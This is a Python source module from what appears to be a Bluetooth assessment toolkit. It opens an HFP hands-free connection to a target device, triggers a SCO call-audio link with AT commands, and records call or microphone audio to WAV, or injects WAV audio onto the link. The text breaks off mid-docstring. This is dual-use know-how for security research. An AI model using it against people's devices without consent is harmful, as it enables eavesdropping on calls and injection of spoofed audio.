"""HFP SCO call-audio capture/inject (Phase D2 — CVSD narrowband).

Establishes an HFP Service-Level Connection as HF, triggers an audio connection
(so the AG brings up the (e)SCO link), then captures the SCO PCM stream to a WAV
file (or injects a WAV onto the link). CVSD narrowband only — the controller
performs CVSD, so HCI SCO carries 8 kHz / 16-bit linear PCM and no software codec
is needed. Wideband mSBC (Transparent eSCO) is Phase D3.

Reuses the HF SLC session, the raw SCO transport, and the shared decoders; adds no
new transport. See ``bleep/docs/sco_audio.md``.
"""

from __future__ import annotations

import re
import socket
import struct
import threading
import time
import wave
from typing import Any, Dict

from bleep.core.log import print_and_log, LOG__GENERAL, LOG__DEBUG, LOG__USER
from bleep.core.event_log import log_event
# Shared SCO PCM constants + WAV writer (single source of truth in the transport layer).
from bleep.protocols.sco import SCO_RATE, SCO_WIDTH, MSBC_RATE, write_pcm_to_wav

__all__ = ["record_call", "play_file", "ag_capture_call", "capture_link_to_wav",
           "capture_link_raw", "record_hfp_mic", "SCO_RATE", "SCO_WIDTH", "MSBC_RATE"]

_DAEMON_BACKENDS = ("pulseaudio", "pipewire", "pipewire_native", "bluealsa")

# WC-2: normalise any SCO codec token to a readable name so classic-sco and audio-record --hfp
# surface the negotiated codec identically.
_SCO_CODEC_NAMES = {
    "cvsd": "CVSD", "1": "CVSD",
    "msbc": "mSBC", "wbs": "mSBC", "wideband": "mSBC", "2": "mSBC",
    "lc3-swb": "LC3-SWB", "lc3_swb": "LC3-SWB", "lc3swb": "LC3-SWB", "3": "LC3-SWB",
}


def _readable_sco_codec(token) -> "str | None":
    """Normalise an SCO codec token to a readable name (CVSD/mSBC/LC3-SWB), or None.

    Accepts a requested air-codec string (``cvsd``/``msbc``…), an HFP ``+BCS`` codec id
    (``1``/``2``/``3``), or a BlueALSA ``Selected codec`` name (already readable). Unknown
    tokens pass through unchanged so nothing is lost.
    """
    if token in (None, ""):
        return None
    return _SCO_CODEC_NAMES.get(str(token).strip().lower(), str(token))


def _annotate_sco_codec(res: Dict[str, Any], mac: str, adapter, backend: str) -> None:
    """Best-effort: set ``res['sco_codec']`` to the negotiated SCO codec name (WC-2).

    The daemon+BlueALSA path reads the negotiated codec from ``bluealsa-cli info`` (the same source
    as ``audio-record --hfp``); the raw path uses the AG-negotiated ``+BCS`` (``slc.selected_codec``),
    falling back to the requested air codec. Never raises; leaves ``sco_codec=None`` when unknown
    (e.g. a PulseAudio/PipeWire daemon capture, where the negotiated codec is not cheaply queryable).
    """
    try:
        if res.get("method") == "daemon" and backend == "bluealsa":
            from bleep.ble_ops.audio.audio_system import _find_bluealsa_sco_source
            from bleep.ble_ops.audio.audio_tools import AudioToolsHelper
            h = AudioToolsHelper()
            src = _find_bluealsa_sco_source(h, mac, adapter=adapter)
            res["sco_codec"] = _readable_sco_codec(h.bluealsa_sco_codec(src)) if src else None
        else:  # raw path (incl. a daemon→raw fallback)
            slc = res.get("slc")
            sel = slc.get("selected_codec") if isinstance(slc, dict) else None
            res["sco_codec"] = _readable_sco_codec(sel or res.get("codec"))
    except Exception:  # noqa: BLE001 — codec surfacing is advisory; never break a capture
        res.setdefault("sco_codec", None)


def record_hfp_mic(mac: str, out_wav: str, *, duration: float = 10.0,
                   adapter=None, method: str = "auto", trigger: str = "bcc",
                   codec: str = "cvsd", reconnect_retry: bool = True) -> Dict[str, Any]:
    """Backend-aware HFP microphone capture — the single entry point that arbitrates
    between the daemon audio stack and the raw-SCO path.

    *method*:
      - ``"daemon"`` — host audio stack via
        :func:`bleep.ble_ops.audio.audio_system.system_record_hfp`
        (BlueALSA / PulseAudio / PipeWire); cooperates with the daemon that owns SCO.
      - ``"raw"`` — daemon-independent :func:`record_call` over ``BTPROTO_SCO``.
      - ``"auto"`` (default) — use the daemon path when a host audio daemon is present
        (raw SCO fights the daemon and fails on such hosts), else raw; if the daemon
        path yields no audio it falls back to raw.

    *codec* selects the air codec for the raw path: ``"cvsd"`` (narrowband 8 kHz) or
    ``"msbc"`` (wideband/WBS, Transparent eSCO). The daemon path auto-detects the
    negotiated rate from BlueALSA (mSBC → 16 kHz) regardless of this argument. On the
    raw path, mSBC frames are captured as an encoded ``.msbc`` sidecar (PCM decode is
    Phase A, :mod:`bleep.ble_ops.audio.msbc`); the daemon path yields decoded PCM.

    Returns a normalized dict ``{method, wav, error, analysis, …}`` (plus raw-path
    ``bytes``/``seconds`` when applicable). ``analysis`` is the shared sox verdict.
    """
    from bleep.ble_ops.audio.audio_tools import get_audio_backend, analyze_audio_content

    backend = get_audio_backend()
    chosen = method
    if method == "auto":
        chosen = "daemon" if backend in _DAEMON_BACKENDS else "raw"

    def _raw() -> Dict[str, Any]:
        r = record_call(mac, out_wav, duration=duration, adapter=adapter,
                        trigger=trigger, codec=codec)
        r["method"] = "raw"
        return r

    if chosen == "daemon":
        from bleep.ble_ops.audio.audio_system import system_record_hfp
        print_and_log(f"[hfp-audio] capturing via daemon backend '{backend}' "
                      f"(system_record_hfp)", LOG__GENERAL)

        def _daemon():
            o = bool(system_record_hfp(mac, out_wav, duration_sec=int(round(duration))))
            return o, analyze_audio_content(out_wav)

        ok, analysis = _daemon()
        reconnected = False
        if reconnect_retry and ok and not analysis.get("has_content"):
            # Link came up but the mic was flat — a headset may have idled its mic
            # (HSP power-saving). A reconnect reliably restores it; retry once.
            from bleep.ble_ops.classic.connect import reconnect_device
            print_and_log("[hfp-audio] flat capture; reconnecting the device and retrying…",
                          LOG__GENERAL)
            if reconnect_device(mac, adapter=adapter):
                reconnected = True
                ok, analysis = _daemon()
        res: Dict[str, Any] = {"method": "daemon", "backend": backend, "wav": out_wav,
                               "reconnected": reconnected,
                               "error": None if ok else "daemon HFP capture failed"}
        if method == "auto" and (not ok or not analysis.get("has_content")):
            # Daemon produced nothing usable even after retry — fall back to raw SCO.
            print_and_log("[hfp-audio] daemon path produced no audio; falling back to raw SCO",
                          LOG__DEBUG)
            res = _raw()
            analysis = analyze_audio_content(out_wav)
        res["analysis"] = analysis
        _flag_silent(res, analysis)
        _annotate_sco_codec(res, mac, adapter, backend)   # WC-2
        return res

    res = _raw()
    res["analysis"] = analyze_audio_content(out_wav) if res.get("bytes") else None
    _flag_silent(res, res["analysis"])
    _annotate_sco_codec(res, mac, adapter, backend)   # WC-2
    return res


def play_hfp(mac: str, wav_path: str, *, method: str = "auto", codec: str = "cvsd",
             trigger: str = "bcc", adapter=None, pace: bool = True,
             mtu_mode="auto") -> Dict[str, Any]:
    """Backend-aware HFP audio **inject** — arbitrates between the daemon path and raw SCO
    (symmetric to :func:`record_hfp_mic`).

    *method*:
      - ``"daemon"`` — play via the BlueALSA SCO sink PCM
        (:func:`bleep.ble_ops.audio.audio_system.system_play_hfp`); **BlueALSA owns the HFP-AG
        + SCO**. This is the **USB/IP-compatible** inject path (the raw ``BTPROTO_SCO`` TX path
        does not carry audio over USB/IP). Requires BlueALSA running as HFP-AG and the headset
        connected; BLEEP does **not** open its own SLC here, so ``codec``/``trigger``/``pace``/
        ``mtu_mode`` do not apply.
      - ``"raw"`` — BLEEP opens its own SLC + raw ``BTPROTO_SCO`` (:func:`play_file`); native-USB.
      - ``"auto"`` (default) — daemon when a host audio daemon owns SCO, else raw.

    Unlike capture, ``auto`` does **not** fall back daemon→raw: over USB/IP raw TX cannot carry
    audio, and a daemon failure usually means BlueALSA-AG is not set up (which raw cannot fix) —
    so the daemon error carries setup guidance instead. Returns ``{method, wav, error, …}``.
    """
    from bleep.ble_ops.audio.audio_tools import get_audio_backend

    backend = get_audio_backend()
    chosen = method
    if method == "auto":
        chosen = "daemon" if backend in _DAEMON_BACKENDS else "raw"

    if chosen == "daemon":
        from bleep.ble_ops.audio.audio_system import system_play_hfp
        print_and_log(f"[hfp-audio] injecting via daemon backend '{backend}' (system_play_hfp)",
                      LOG__GENERAL)
        ok = bool(system_play_hfp(mac, wav_path))
        return {"method": "daemon", "backend": backend, "wav": wav_path, "mac": mac,
                "error": None if ok else ("daemon HFP inject failed — needs BlueALSA running as "
                                          "HFP-AG with the headset connected (see "
                                          "bleep/docs/sco_audio.md)")}

    res = play_file(mac, wav_path, codec=codec, trigger=trigger, adapter=adapter,
                    pace=pace, mtu_mode=mtu_mode)
    res["method"] = "raw"
    return res


def _flag_silent(res: Dict[str, Any], analysis) -> None:
    """Add an operator hint when a capture came up but carried no live audio.

    A headset/HSP peer can idle its microphone under repeated SCO setup/teardown
    with no active call, yielding a flat (silence-floor) stream until it is
    reconnected — distinguish that from a genuine failure.
    """
    if res.get("error"):
        return
    if analysis and not analysis.get("has_content"):
        res["hint"] = ("link came up but no live audio was captured — the device may "
                       "have idled its mic (HSP power-saving under repeated SCO); "
                       "reconnect it, or capture during an active call.")


def _resolve_src(adapter):
    """Map an adapter selector to a local BD-address for SCO source binding.

    *adapter* may be ``None`` (kernel picks the controller — normally the one
    holding the ACL), a BD-address (used verbatim), or an ``hciX`` name (resolved
    to its Adapter1 ``Address`` over D-Bus). On a multi-adapter host this pins the
    (e)SCO link onto the controller that actually routes SCO over HCI. Returns
    ``None`` on any failure so capture still proceeds with kernel selection.
    """
    if not adapter:
        return None
    a = str(adapter).strip()
    if a.count(":") == 5:                 # already a BD-address
        return a.upper()
    try:
        from bleep.dbuslayer.adapter import system_dbus__bluez_adapter
        addr = system_dbus__bluez_adapter(a).get_address()
        if addr:
            print_and_log(f"[SCO] adapter {a} → source {addr}", LOG__DEBUG)
            return str(addr).upper()
    except Exception as exc:              # pragma: no cover — D-Bus/env dependent
        print_and_log(f"[SCO] could not resolve adapter {adapter!r}: {exc}", LOG__DEBUG)
    return None


def _slc_and_trigger(sess, codec: str, trigger: str) -> Dict[str, Any]:
    """Run the HF SLC handshake, force a codec, and request an audio connection.

    Returns a small dict describing the negotiated codec selection. ``codec``
    ``cvsd`` advertises CVSD only (forces narrowband PCM over SCO); ``trigger``
    ``bcc`` uses ``AT+BCC`` (codec connection), ``bvra`` uses ``AT+BVRA=1`` (voice
    recognition), ``none`` relies on an already-active call.
    """
    from bleep.ble_ops.classic.hfp_state import hf_feature_bitmask, parse_brsf

    hf_feats = ["ecnr", "3way", "cli", "ecs", "codec_neg"]
    if trigger == "bvra":
        # The AG only honours AT+BVRA (and keeps the VR (e)SCO up) when the HF
        # advertises the Voice-Recognition feature — without this bit the AG
        # ignores the trigger and no audio session is sustained.
        hf_feats.append("voice_recognition")
    hf_mask = hf_feature_bitmask(hf_feats)
    brsf, _ = sess.command(f"AT+BRSF={hf_mask}")
    ag = parse_brsf(brsf[0]) if brsf else None
    # Advertise CVSD-only to force narrowband PCM (no mSBC/software codec needed).
    sess.command("AT+BAC=1" if codec == "cvsd" else "AT+BAC=1,2")
    sess.command("AT+CIND=?")
    sess.command("AT+CIND?")
    sess.command("AT+CMER=3,0,0,1")

    selected = None
    if trigger == "bcc":
        sess.command("AT+BCC")                 # request the AG to set up the codec conn
        # AG answers with an unsolicited +BCS:<id>; ack it with AT+BCS=<id>.
        for code in sess.collect_unsolicited(2.0):
            if code.startswith("+BCS:"):
                selected = "".join(ch for ch in code if ch.isdigit())
                sess.command(f"AT+BCS={selected}")
                break
    elif trigger == "bvra":
        sess.command("AT+BVRA=1")              # voice recognition → opens SCO audio
    return {"ag_brsf": ag, "selected_codec": selected, "trigger": trigger}


def _run_bcs_responder(sess, stop: "threading.Event", neg: Dict[str, Any]) -> None:
    """Continuously ack the AG's ``+BCS`` codec selection until *stop* is set.

    For an **already-active call**, the AG sends ``+BCS`` on its own schedule once it
    decides to route audio to the newly-connected HF (not necessarily within the
    one-shot window after ``AT+BCC``). Without a running responder the HF never
    replies ``AT+BCS=<id>``, so the AG never opens the (e)SCO (or resets it). This
    runs on the RFCOMM **session** only — the SCO ``accept()`` uses a different
    socket — so it is safe to run concurrently with the accept, and it is what makes
    ``classic-sco trigger --trigger none`` work for live calls (incl. wideband).

    Records the last-selected codec id into ``neg["selected_codec"]``.
    """
    while not stop.is_set():
        try:
            for ln in sess.collect_unsolicited(0.3):
                if ln.startswith("+BCS:"):
                    digits = "".join(ch for ch in ln if ch.isdigit())
                    if digits:
                        sess.command(f"AT+BCS={digits}")
                        neg["selected_codec"] = digits
                        print_and_log(f"[SCO] +BCS:{digits} -> AT+BCS={digits} "
                                      f"({'mSBC' if digits == '2' else 'CVSD'})", LOG__DEBUG)
        except OSError:
            break


# Module-local, patchable sleep indirection. Tests patch this symbol
# (``hfp_audio._sleep``) to neutralize or count the mode's **own** sleeps, instead of
# patching the shared ``time.sleep`` globally — a global patch also counts stray sleeps
# from leftover background threads under heavy test load, which made
# ``test_no_pace_skips_sleep`` flaky in the full suite.
_sleep = time.sleep


def _open_sco(mac: str, *, attempts: int, connect_timeout: float, src=None,
              transparent: bool = False):
    """Bring up the SCO link (HF-initiated connect, with retries once audio is
    requested). Returns a :class:`ScoLink` or raises the last OSError. *src*, when
    given, is the local adapter BD-address to originate the link from. *transparent*
    requests the Transparent air-mode (wideband mSBC/WBS)."""
    from bleep.protocols.sco import sco_connect, ScoLink

    last = None
    for i in range(attempts):
        try:
            return ScoLink(sco_connect(mac, src=src, timeout=connect_timeout,
                                       transparent=transparent), adapter=src)  # T1-1 MTU hint
        except OSError as exc:
            last = exc
            print_and_log(f"[SCO] connect attempt {i + 1}/{attempts} failed: {exc}",
                          LOG__DEBUG)
            _sleep(0.5)
    raise last if last is not None else OSError("SCO connect failed")


def _accept_or_connect(mac: str, listener, *, attempts: int, connect_timeout: float,
                       src=None, transparent: bool = False,
                       prefer_initiate: bool = False,
                       never_originate: bool = False):
    """Bring up the (e)SCO either by accepting a peer-initiated one or by originating it.

    Default (``prefer_initiate=False``): ``accept()`` an incoming (e)SCO first, then fall
    back to originating one — fits the honeypot case where the connecting peer opens the
    audio. With ``prefer_initiate=True`` (T1-2 Path A): the host **originates** the (e)SCO
    first (the AG→HF direction a headset waits for), yielding the host-initiated
    Setup-Sync-Connection promptly instead of after the accept() timeout; it falls back to
    ``accept()`` if a listener is available and the connect fails.

    With ``never_originate=True`` (§12.6 pure-accept, HF-role wideband): **only** ``accept()``
    the AG-initiated (e)SCO on the pre-armed listener and never originate one. Originating is
    what downgraded the link to CVSD on-air (fixbv3: 71 host Setup-Sync), so a pure-accept HF
    surfaces an accept timeout to the caller (whose wideband→CVSD fallback decides) instead of
    silently bringing up a CVSD link. Requires a listener; mutually exclusive with
    ``prefer_initiate`` (the pure-accept gate wins).

    The accept is a kernel **auto-accept** (on-air s126/F6: the Accept command is composed by the
    kernel sub-2 ms after the AG's Connect Request, from the *listening* socket's voice setting),
    so a wideband accept is driven by presenting the listener as Transparent (``transparent=True``
    on :func:`sco_listen`, §12.6c) — not by any post-accept socket-option on the accepted fd."""
    from bleep.protocols.sco import ScoLink

    if never_originate and listener is None:
        raise OSError("pure-accept (never_originate) requires a pre-armed SCO listener")

    if prefer_initiate and not never_originate:
        try:
            link = _open_sco(mac, attempts=attempts, connect_timeout=connect_timeout,
                             src=src, transparent=transparent)
            if listener is not None:
                try:
                    listener.close()
                except OSError:
                    pass
            return link
        except OSError as exc:
            if listener is None:
                raise
            print_and_log(f"[SCO] AG-initiated connect failed ({exc}); trying accept",
                          LOG__DEBUG)

    if listener is not None:
        try:
            conn, _addr = listener.accept()
            print_and_log("[SCO] accepted peer-initiated (e)SCO", LOG__DEBUG)
            return ScoLink(conn, adapter=src)           # T1-1 MTU hint (local adapter BD-address)
        except (OSError, socket.timeout) as exc:
            if never_originate:
                # §12.6 pure-accept: do NOT originate — surface the accept timeout so the caller's
                # wideband→CVSD fallback can decide, rather than bringing up a downgraded CVSD link.
                print_and_log(f"[SCO] pure-accept window elapsed ({exc}); not originating (§12.6)",
                              LOG__DEBUG)
                raise
            print_and_log(f"[SCO] accept failed ({exc}); originating (e)SCO instead",
                          LOG__DEBUG)
        finally:
            try:
                listener.close()
            except OSError:
                pass
    return _open_sco(mac, attempts=attempts, connect_timeout=connect_timeout, src=src,
                     transparent=transparent)


def record_call(
    mac: str,
    out_wav: str,
    *,
    duration: float = 10.0,
    codec: str = "cvsd",
    trigger: str = "bcc",
    connect_timeout: float = 8.0,
    sco_attempts: int = 6,
    adapter=None,
) -> Dict[str, Any]:
    """Capture HFP call audio from *mac* to *out_wav*.

    *codec* selects the air codec: ``"cvsd"`` (narrowband, 8 kHz PCM → WAV, the
    controller performs CVSD) or ``"msbc"`` (wideband/WBS). mSBC requires the
    **Transparent eSCO** air-mode; this raw path then captures the *encoded* mSBC
    bitstream to a ``.msbc`` sidecar (decoding to 16 kHz PCM is Phase A —
    :mod:`bleep.ble_ops.audio.msbc`). For decoded wideband audio today use the
    daemon path (BlueALSA negotiates and decodes mSBC).

    *adapter* (``hciX`` or a BD-address) pins the local controller the (e)SCO link
    originates/listens on — needed on multi-adapter hosts where only some
    controllers route SCO over HCI. ``None`` lets the kernel choose.

    Returns a result dict (frames/bytes/seconds/codec/wav/error). Best-effort and
    hardware-dependent: if the controller does not route SCO over HCI, no audio
    arrives (see ``classic-sco check`` / the SCO-over-HCI playbook).
    """
    wideband = str(codec).lower() in ("msbc", "wbs", "wideband", "lc3-swb", "lc3_swb", "lc3swb", "lc3")
    from bleep.core.interaction import require_path
    from bleep.ble_ops.classic.sdp import discover_service_channel
    from bleep.ble_ops.classic.connect import rfcomm_open_with_profile_release
    from bleep.bt_ref.constants import HFP_AUDIO_GATEWAY_UUID
    from bleep.ble_ops.classic.hfp_client import HfProbeSession, HfpAgReport

    require_path("rfcomm-at")
    mac = mac.strip().upper()
    result: Dict[str, Any] = {
        "mac": mac, "wav": out_wav, "codec": codec, "trigger": trigger,
        "frames": 0, "bytes": 0, "seconds": 0.0, "slc": None, "error": None,
    }

    channel = discover_service_channel(mac, "0x111F")
    if channel is None:
        result["error"] = "no HFP-AG service record (0x111F) found"
        return result

    src = _resolve_src(adapter)
    rfc = rfcomm_open_with_profile_release(mac, channel,
                                           release_uuid=HFP_AUDIO_GATEWAY_UUID.lower(),
                                           timeout=connect_timeout, adapter=adapter,
                                           acl_timeout=connect_timeout + 12)
    # An (e)SCO link must ride the SAME controller as the ACL. When the caller did
    # not pin an adapter, bind SCO to whichever controller the ACL actually landed
    # on (a bonded peer can have Device1 objects under several adapters).
    if src is None:
        from bleep.ble_ops.classic.connect import connected_adapter_address
        src = connected_adapter_address(mac)
        if src:
            print_and_log(f"[SCO] auto-bound to ACL controller {src}", LOG__DEBUG)
    result["adapter"] = adapter
    result["src"] = src
    sess = HfProbeSession(rfc, report=HfpAgReport(mac=mac, channel=channel))
    link = None
    log_event("hfp", "sco_record_start", peer_mac=mac,
              detail={"codec": codec, "trigger": trigger, "adapter": adapter, "src": src})
    try:
        # Listen for the AG-initiated (e)SCO BEFORE triggering audio (HFP's normal
        # direction is AG → HF); accept() catches it, else fall back to connect.
        listener = None
        try:
            from bleep.protocols.sco import sco_listen, _ANY_ADDR
            # Wideband (mSBC) rides a Transparent (e)SCO — the accept socket must
            # request that air-mode too, or an incoming mSBC link cannot be accepted.
            listener = sco_listen(src or _ANY_ADDR, transparent=wideband)
            listener.settimeout(connect_timeout)
        except OSError as exc:
            print_and_log(f"[SCO] listen unavailable ({exc}); will try connect", LOG__DEBUG)
        result["slc"] = _slc_and_trigger(sess, codec, trigger)
        # Keep acking the AG's +BCS for the whole accept window: on a live call the
        # AG negotiates the codec on its own schedule, so a one-shot ack is not
        # enough. The responder runs on the RFCOMM session while accept() blocks on
        # the (separate) SCO socket.
        neg = {"selected_codec": (result["slc"] or {}).get("selected_codec")}
        bcs_stop = threading.Event()
        bcs_thr = threading.Thread(target=_run_bcs_responder, args=(sess, bcs_stop, neg),
                                   name="hfp-bcs-responder", daemon=True)
        bcs_thr.start()
        try:
            link = _accept_or_connect(mac, listener, attempts=sco_attempts,
                                      connect_timeout=connect_timeout, src=src,
                                      transparent=wideband)
        finally:
            bcs_stop.set()
            bcs_thr.join(timeout=1.0)
        if neg.get("selected_codec") and isinstance(result.get("slc"), dict):
            result["slc"]["selected_codec"] = neg["selected_codec"]
        result["mtu"] = link.mtu
        print_and_log(f"[SCO] link up (mtu={link.mtu}); capturing {duration:.0f}s…",
                      LOG__GENERAL)
        if wideband:
            # Transparent air-mode carries *encoded* mSBC frames, not linear PCM.
            # Capture the raw bitstream to a .msbc sidecar, then decode it to 16 kHz
            # PCM via libsbc (Phase D3b/A, bleep.ble_ops.audio.msbc) when available.
            # The sidecar is always kept (it is the decoder's input / evidence).
            from bleep.ble_ops.audio import msbc as _msbc
            raw_path = _msbc_sidecar_path(out_wav)
            nbytes, frames, seconds = capture_link_raw(link, raw_path, duration=duration)
            result.update({"bytes": nbytes, "frames": frames, "seconds": seconds,
                           "wideband": True, "raw_msbc_path": raw_path,
                           "pcm_decoded": False})
            if nbytes and _msbc.msbc_available():
                dec = _msbc.decode_sidecar_to_wav(raw_path, out_wav)
                if not dec.get("error") and dec.get("pcm_bytes"):
                    result.update({"pcm_decoded": True, "wav": out_wav,
                                   "msbc_frames": dec["frames"], "seconds": dec["seconds"]})
                    result["note"] = (f"mSBC decoded via libsbc → {out_wav} "
                                      f"({dec['seconds']}s, 16 kHz); encoded sidecar kept "
                                      f"at {raw_path}.")
                else:
                    result["note"] = (f"mSBC captured ({raw_path}) but decode failed: "
                                      f"{dec.get('error')}. Try --audio-method daemon.")
            else:
                result["note"] = ("mSBC over Transparent eSCO captured as encoded bitstream "
                                  f"({raw_path}); libsbc unavailable for raw decode — use "
                                  "--audio-method daemon (BlueALSA decodes mSBC → 16 kHz PCM) "
                                  "or install libsbc1.")
            print_and_log(f"[SCO] {result['note']}", LOG__USER)
        else:
            nbytes, frames, seconds = capture_link_to_wav(link, out_wav, duration=duration)
            result["bytes"], result["frames"], result["seconds"] = nbytes, frames, seconds
    except OSError as exc:
        result["error"] = (
            f"SCO audio capture failed: {exc} (controller may not route SCO over "
            "HCI, or no audio is active — see bleep/docs/sco_audio.md)"
        )
    finally:
        if link is not None:
            link.close()
        try:
            if trigger == "bvra":
                sess.command("AT+BVRA=0")
        except OSError:
            pass
        try:
            rfc.close()
        except OSError:
            pass
        log_event("hfp", "sco_record_end", peer_mac=mac,
                  detail={"bytes": result["bytes"], "error": result["error"]})
    return result


def trigger_and_validate(
    mac: str,
    out_wav: str,
    *,
    codec: str = "cvsd",
    trigger: str = "bcc",
    duration: float = 8.0,
    adapter=None,
) -> Dict[str, Any]:
    """Establish → verify → validate a call-audio (e)SCO via an explicit AT trigger.

    One pass over the full lifecycle (see the "(e)SCO lifecycle" section of
    ``bleep/docs/sco_audio.md``): run the HF SLC, bring up audio with *trigger* (``bcc`` = AT+BCC
    codec connection, ``bvra`` = AT+BVRA voice recognition, ``none`` = rely on an
    already-active call), **accept** the AG-initiated (e)SCO, capture it (CVSD → WAV;
    mSBC → Transparent-eSCO raw bitstream, decoded to 16 kHz when libsbc is present),
    then analyse the result. Returns a staged verdict::

        {"passed": bool, "error": str|None,
         "establish": {slc, selected_codec, trigger, accepted},
         "verify":    {data_flowing, bytes, frames, seconds, wideband, mtu},
         "validate":  {wav, rate_hint, non_silent, rms, verdict, pcm_decoded}}

    The returned ``establish`` dict carries ``{slc, selected_codec, ag_brsf,
    trigger, error}``; ``verify`` ``{data_flowing, bytes, frames, seconds, wideband,
    mtu}``; ``validate`` ``{wav, rate_hint, non_silent, rms, verdict, pcm_decoded,
    raw_msbc_path}``.

    ``passed`` is True only when audio flowed **and** the captured WAV is non-silent
    — i.e. a real, usable (e)SCO, not just a momentarily-open link. This is the
    daemon-independent raw path; it needs the SCO listener free (stop BlueALSA on the
    chosen adapter if ``sco_listen`` reports ``Errno 98``).
    """
    from bleep.ble_ops.audio.audio_tools import analyze_audio_content

    wideband = str(codec).lower() in ("msbc", "wbs", "wideband", "lc3-swb", "lc3_swb", "lc3swb", "lc3")
    log_event("hfp", "sco_trigger_start", peer_mac=mac, adapter=adapter,
              detail={"codec": codec, "trigger": trigger, "duration": duration})
    try:
        res = record_call(mac, out_wav, duration=duration, codec=codec,
                          trigger=trigger, adapter=adapter)
    except OSError as exc:
        # record_call brings up the RFCOMM/SLC *before* its own try-block, so an
        # unreachable target / refused ACL surfaces here — return a clean verdict
        # (and log it) rather than letting the exception escape the subcommand.
        res = {"mac": mac, "wav": out_wav, "codec": codec, "trigger": trigger,
               "frames": 0, "bytes": 0, "seconds": 0.0, "slc": None,
               "error": f"HFP connect/SLC failed: {exc}"}
    slc = res.get("slc") or {}
    analysis = analyze_audio_content(res.get("wav") or out_wav) if res.get("bytes") else None

    establish = {
        "slc": slc,
        "selected_codec": slc.get("selected_codec"),
        "ag_brsf": slc.get("ag_brsf"),
        "trigger": trigger,
        "error": res.get("error"),
    }
    verify = {
        "data_flowing": bool(res.get("bytes")),
        "bytes": res.get("bytes", 0),
        "frames": res.get("frames", 0),
        "seconds": res.get("seconds", 0.0),
        "wideband": bool(res.get("wideband", wideband)),
        "mtu": res.get("mtu"),
    }
    validate = {
        "wav": res.get("wav"),
        "rate_hint": 16000 if res.get("pcm_decoded") else (None if wideband else 8000),
        "non_silent": bool(analysis.get("has_content")) if analysis else False,
        "rms": analysis.get("rms_amplitude") if analysis else None,
        "verdict": analysis.get("verdict") if analysis else None,
        "pcm_decoded": res.get("pcm_decoded"),
        "raw_msbc_path": res.get("raw_msbc_path"),
    }
    passed = bool(verify["data_flowing"] and validate["non_silent"] and not res.get("error"))
    hint = None
    err = res.get("error") or ""
    if not passed:
        if "Errno 98" in err or "Address already in use" in err:
            hint = ("the SCO listener is held by a daemon (BlueALSA?) — stop it on this "
                    "adapter so the raw path can accept the AG-initiated (e)SCO.")
        elif ("Errno 38" in err or "Errno 111" in err) and trigger != "none":
            hint = ("AG did not open/sustain the (e)SCO — a daemon may hold the listener "
                    "(forcing an HF-initiated connect the AG refuses), or there is no audio "
                    "reason. Free the listener and use a live call, or --trigger bvra.")
        elif "Errno 104" in err or (verify["data_flowing"] and not validate["non_silent"]):
            hint = ("link opened but no sustained/non-silent audio — the AG dropped it "
                    "(no active call/VR session to carry audio). See the (e)SCO lifecycle "
                    "section of bleep/docs/sco_audio.md.")
    log_event("hfp", "sco_trigger_validate", peer_mac=mac, adapter=adapter,
              detail={"codec": codec, "trigger": trigger, "passed": passed,
                      "selected_codec": establish["selected_codec"],
                      "data_flowing": verify["data_flowing"],
                      "non_silent": validate["non_silent"], "rms": validate["rms"],
                      "error": res.get("error")})
    return {
        "mac": mac, "codec": codec, "trigger": trigger,
        "establish": establish, "verify": verify, "validate": validate,
        "passed": passed, "error": res.get("error"), "note": res.get("note"),
        "hint": hint,
    }


def _prepare_inject(wav_path: str, codec: str) -> Dict[str, Any]:
    """Load + encode a WAV for SCO injection — shared by :func:`play_file` (HF role)
    and :func:`ag_play_file` (AG/honeypot role), so both use one codec path.

    Returns ``{"wideband": bool, "bytes": int}`` plus either ``"packets"`` +
    ``"frame_period"`` (mSBC, ready to send) or ``"pcm"`` (CVSD, chunked after the
    SCO MTU is known). On a format/codec problem returns ``{"error": msg}``.
    """
    wideband = str(codec).lower() in ("msbc", "wbs", "wideband", "lc3-swb", "lc3_swb", "lc3swb", "lc3")
    if wideband:
        from bleep.ble_ops.audio import msbc as _msbc
        if not _msbc.msbc_available():
            return {"error": ("libsbc unavailable — cannot mSBC-encode for wideband "
                              "injection (install libsbc1). CVSD inject still works.")}
        try:
            air, _meta = _msbc.encode_wav_to_msbc_air(wav_path)
        except ValueError as exc:
            return {"error": str(exc)}
        packets = [air[i:i + _msbc.MSBC_PACKET_LEN]
                   for i in range(0, len(air), _msbc.MSBC_PACKET_LEN)]
        return {"wideband": True, "bytes": len(air), "packets": packets,
                "frame_period": _msbc.MSBC_FRAME_DURATION_S}
    with wave.open(wav_path, "rb") as wav:
        if (wav.getframerate() != SCO_RATE or wav.getsampwidth() != SCO_WIDTH
                or wav.getnchannels() != 1):
            return {"error": (f"CVSD inject needs {SCO_RATE} Hz / 16-bit / mono WAV "
                              f"(got {wav.getframerate()}Hz/{wav.getsampwidth()*8}bit/"
                              f"{wav.getnchannels()}ch)")}
        pcm = wav.readframes(wav.getnframes())
    return {"wideband": False, "bytes": len(pcm), "pcm": pcm}


def _peer_caps_for(mac, codec=None):
    """Best-effort :class:`PeerCaps` for *mac* so the TX-frame estimate can use the
    Peripheral's capabilities (HFP vs HSP air-packet class). Carries the negotiated
    *codec* as a known air mode. Returns None if caps can't be built (never raises)."""
    try:
        from bleep.core import capabilities as _caps
        pc = _caps.peer(str(mac)) if mac else None
        if pc is not None and codec:
            import dataclasses as _dc
            pc = _dc.replace(pc, sco_air_modes=frozenset({str(codec).lower()}))
        return pc
    except Exception:  # noqa: BLE001 — caps are an estimate input only
        return None


def _emit_sco_transport_report(src) -> None:
    """Log the SCO transport investigation (B): controller MTU, USB/IP vs native, isoc
    alt-setting heuristic, dmesg SCO errors, verdict. Best-effort; never raises."""
    try:
        from bleep.analysis.sco_transport import sco_transport_report, format_report
        print_and_log(format_report(sco_transport_report(src)), LOG__GENERAL)
    except Exception:  # noqa: BLE001 — diagnostic only
        pass


def _sco_mtu_probe(mode, src, peer):
    """When ``mode == "probe"``: emit the transport report and start a passive HCI-monitor
    :class:`ScoMtuProbe` (so the negotiated air packet can be read after the link is up).
    Returns the probe (to close later) or None. Best-effort; never raises."""
    if mode != "probe":
        return None
    _emit_sco_transport_report(src)
    try:
        from bleep.protocols.sco_mon import ScoMtuProbe
        return ScoMtuProbe(src, peer).start()
    except Exception:  # noqa: BLE001 — monitor is best-effort; chain still resolves the MTU
        return None


def _resolve_tx_frame(link, mode, *, peer_mac, codec, probe):
    """Resolve the CVSD TX frame size for the ``--sco-mtu`` *mode* (``auto``/``probe``/``safe``
    or an explicit int). ``probe`` feeds the HCI-monitor air packet into the chain; ``safe``
